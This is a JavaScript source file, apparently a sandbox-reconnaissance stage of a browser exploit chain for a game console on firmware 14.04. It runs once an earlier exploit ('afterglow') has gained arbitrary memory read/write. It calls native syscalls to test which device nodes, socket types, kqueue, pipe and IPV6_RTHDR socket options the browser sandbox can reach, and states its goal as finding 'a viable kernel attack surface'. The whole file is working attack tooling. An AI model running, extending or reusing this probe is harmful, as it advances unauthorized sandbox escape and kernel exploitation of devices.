// Sandbox probe — runs after ARW is live, reports what's reachable in 14.04 browser sandbox
// Drop-in for afterglow: called from exploit() in afterglow's slot

function probe_open(path) {
  const O_RDONLY = 0;
  const fd = fn.open.invoke(path, O_RDONLY);
  if (fd >= 0) fn.close.invoke(fd);
  return fd;
}

function probe_socket(domain, type, proto) {
  const fd = fn.socket.invoke(domain, type, proto);
  if (fd >= 0) fn.close.invoke(fd);
  return fd;
}

function probe_kqueue() {
  const fd = fn.kqueue.invoke();
  if (fd >= 0) fn.close.invoke(fd);
  return fd;
}

async function probe_main() {
  logger.info('=== SANDBOX PROBE START ===');

  // /dev/* nodes
  const devs = [
    '/dev/apm',
    '/dev/apm0',
    '/dev/deci3p',
    '/dev/dipsw',
    '/dev/gc',
    '/dev/dce',
    '/dev/dce0',
    '/dev/icc_configuration',
    '/dev/kd',
    '/dev/null',
    '/dev/nvs_service',
    '/dev/random',
    '/dev/rnd',
    '/dev/sbl_srv',
    '/dev/sbl_sm',
    '/dev/ttyin',
    '/dev/ttyout',
    '/dev/urandom',
    '/dev/zero',
    '/dev/dmem0',
    '/dev/dmem1',
    '/dev/dmem2',
    '/dev/hmd_cmd',
    '/dev/hmd_snsr',
    '/dev/hmd_3da',
    '/dev/hmd_snap',
    '/dev/input/event0',
    '/dev/input/event1',
    '/dev/input/event2',
    '/dev/console',
    '/dev/ptmx',
  ];

  logger.info('--- /dev open results ---');
  for (const path of devs) {
    const r = probe_open(path);
    if (r >= 0) {
      logger.info(`OPEN OK: ${path} (fd=${r})`);
    } else {
      logger.debug(`blocked:  ${path} (${r})`);
    }
  }

  // kqueue
  {
    const r = probe_kqueue();
    logger.info(`kqueue(): ${r >= 0 ? 'OK fd=' + r : 'BLOCKED ' + r}`);
  }

  // Sockets — AF families
  const AF_UNIX   = 1;
  const AF_INET   = 2;
  const AF_INET6  = 28;
  const AF_ROUTE  = 17;
  const SOCK_STREAM = 1;
  const SOCK_DGRAM  = 2;
  const SOCK_RAW    = 3;

  const sock_tests = [
    ['AF_UNIX   STREAM', AF_UNIX,  SOCK_STREAM, 0],
    ['AF_INET   STREAM', AF_INET,  SOCK_STREAM, 0],
    ['AF_INET   DGRAM',  AF_INET,  SOCK_DGRAM,  0],
    ['AF_INET6  STREAM', AF_INET6, SOCK_STREAM, 0],
    ['AF_INET6  DGRAM',  AF_INET6, SOCK_DGRAM,  0],
    ['AF_INET   RAW',    AF_INET,  SOCK_RAW,    0],
    ['AF_INET6  RAW',    AF_INET6, SOCK_RAW,    0],
    ['AF_ROUTE  DGRAM',  AF_ROUTE, SOCK_RAW,    0],
  ];

  logger.info('--- socket() results ---');
  for (const [label, dom, type, proto] of sock_tests) {
    const r = probe_socket(dom, type, proto);
    if (r >= 0) {
      logger.info(`OPEN OK: socket(${label}) fd=${r}`);
    } else {
      logger.debug(`blocked:  socket(${label}) (${r})`);
    }
  }

  // IPV6_RTHDR setsockopt — still reachable?
  {
    const IPPROTO_IPV6   = 41;
    const IPV6_RTHDR     = 51;
    const IPV6_TCLASS    = 61;
    const IPV6_2292PKTOPTIONS = 25;
    const sock = fn.socket.invoke(AF_INET6, SOCK_DGRAM, 0);
    if (sock >= 0) {
      const buf = mem.alloc(64);
      mem.bset(buf, 64);
      // Try setting a zero-length rthdr to probe availability
      const r = fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_RTHDR, buf, 0);
      logger.info(`setsockopt IPV6_RTHDR (zero): ${r}`);
      const r2 = fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_TCLASS, buf, 4);
      logger.info(`setsockopt IPV6_TCLASS: ${r2}`);
      fn.close.invoke(sock);
      mem.free(buf);
    } else {
      logger.info('AF_INET6 socket blocked — cannot test sockopt');
    }
  }

  // pipe()
  {
    const pair = mem.alloc(8);
    const SYS_pipe = 0x2a;
    fn.pipe = fn.pipe || new NativeFunction(SYS_pipe, 'number');
    const r = fn.pipe.invoke(pair);
    logger.info(`pipe(): ${r === 0 ? 'OK' : 'BLOCKED ' + r}`);
    if (r === 0) {
      const fd0 = arw.view(pair).getInt32(0, true);
      const fd1 = arw.view(pair).getInt32(4, true);
      fn.close.invoke(fd0);
      fn.close.invoke(fd1);
    }
    mem.free(pair);
  }

  // getpid / getuid
  {
    const pid = fn.getpid.invoke();
    logger.info(`getpid(): ${pid}`);
    fn.getuid = fn.getuid || new NativeFunction(0x18, 'number');
    const uid = fn.getuid.invoke();
    logger.info(`getuid(): ${uid}`);
  }

  logger.info('=== PROBE COMPLETE — check log above for OPEN OK lines ===');
  logger.info('Share the results to find a viable kernel attack surface.');

  // Do NOT proceed to afterglow — just probe.
}
